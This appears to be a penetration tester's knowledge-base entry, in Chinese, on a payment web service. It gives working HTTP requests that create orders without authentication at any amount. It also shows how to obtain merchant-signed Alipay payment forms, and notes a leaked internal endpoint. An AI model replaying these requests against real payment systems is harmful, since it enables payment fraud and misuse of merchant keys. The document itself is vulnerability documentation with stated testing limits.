## 优获云消费支付 SPA —— 免鉴权造单 + 服务端代签

### 0. 指纹
- ASP.NET MVC4 支付面，路由形如 `/UhuoApi/<ApiName>`（POST JSON，Jackson 风格报错）与 `/Pay/<Action>`。
- 只挂在 :80 的支付 vhost 上（Host 头切到该站域名；同 IP :8080 同名路径 404）。
- 同 vhost 的只读未授权面（GetShopInfo / GetOrderList 等）见 kb `uhuoapi-getshopinfo-getorderlist-unauth-cross-tenant`（id 563），本条只讲**写面 + 代签面**。

### 1. 免鉴权建单
```
POST /UhuoApi/SetBill?appId=tst&appKey=tst&token=tst HTTP/1.1
Host: pay.<内部域名>
Content-Type: application/json

{"uid":"1","sid":"10145","mid":"10007","oid":"","tolamt":"0.01","usetype":"03",
 "billInfos":[{"paytype":"2","payamt":"0.01"}]}
```
响应：
```
200 {"path":"wss://<内部支付ws域名>/CPWS/pay.ws/","bid":392785736,"udid":0,"status":"00"}
```
要点（均为实测）：
- `appId/appKey/token` 传 `tst`（或任意字符串）都通过；参数不参与校验。
- `tolamt` 完全由请求体控制：`0.01` → bid 392785736；`50` → bid 392785740。
- `sid=99999999`（不存在的商户）→ 仍 `status:"00"` 并分配新 bid 392785743。说明既无鉴权也无 sid/mid 归属校验。
- 响应顺带泄露内部支付长连接地址 `wss://<内部域名>/CPWS/pay.ws/`，可用于进一步定位内部支付服务。

### 2. 服务端私钥代签
```
GET /Pay/AliOrderPay?bid=392785740&urltype=1&money=50&idx=0&oid=&sid=10145&mid=10007&isMaccount=0&udid=0 HTTP/1.1
Host: pay.<内部域名>
```
响应（HTML 表单，注意 token 与 sign 均已截断脱敏）：
```
<form action='http://wappaygw.alipay.com/service/rest.htm'>
  <input type='hidden' name='partner' value='<商户PID:2088101****96393>'/>
  <input type='hidden' name='req_data' value='<auth_and_execute_req><request_token>UTP****$55</request_token></auth_and_execute_req>'/>
  <input type='hidden' name='sec_id' value='MD5'/>
  <input type='hidden' name='sign' value='<REDACTED>'/>
</form>
```
要点：
- `/Pay/AliOrderPay` 无任何鉴权；`bid`、`money` 由 URL 参数决定。
- 服务端持有商户支付宝密钥（`partner` + MD5 `sec_id` + `sign`），对攻击者给的金额直接签名，等于把商户私钥当成签名 oracle 开放给游客。
- 实际资金面影响（是否可完成支付、能否与 SetBill 造出的订单闭环）**未验证**；本条只确证「免鉴权造单 + 可拿到合法签名的支付请求」。

### 3. 判据
- 成立：SetBill 无凭据 → 200 + `status:"00"` + 新 bid；AliOrderPay 无凭据 → 返回含 `partner/sec_id=MD5/sign` 的支付宝表单。
- 不成立：404/空体（节点或 Host 错）、`status != "00"`（sid/mid 业务校验）、AliOrderPay 报错页（bid 非本节点或过期，重新造单）。

### 4. 边界与合规
- 验证时 tolamb 用 0.01，不要打真实大额；不要实际提交表单完成支付（会动真实资金）。
- 生产环境 SetBill 每次成功 = 一行脏数据（bid），验证完记录 bid 便于回收清理。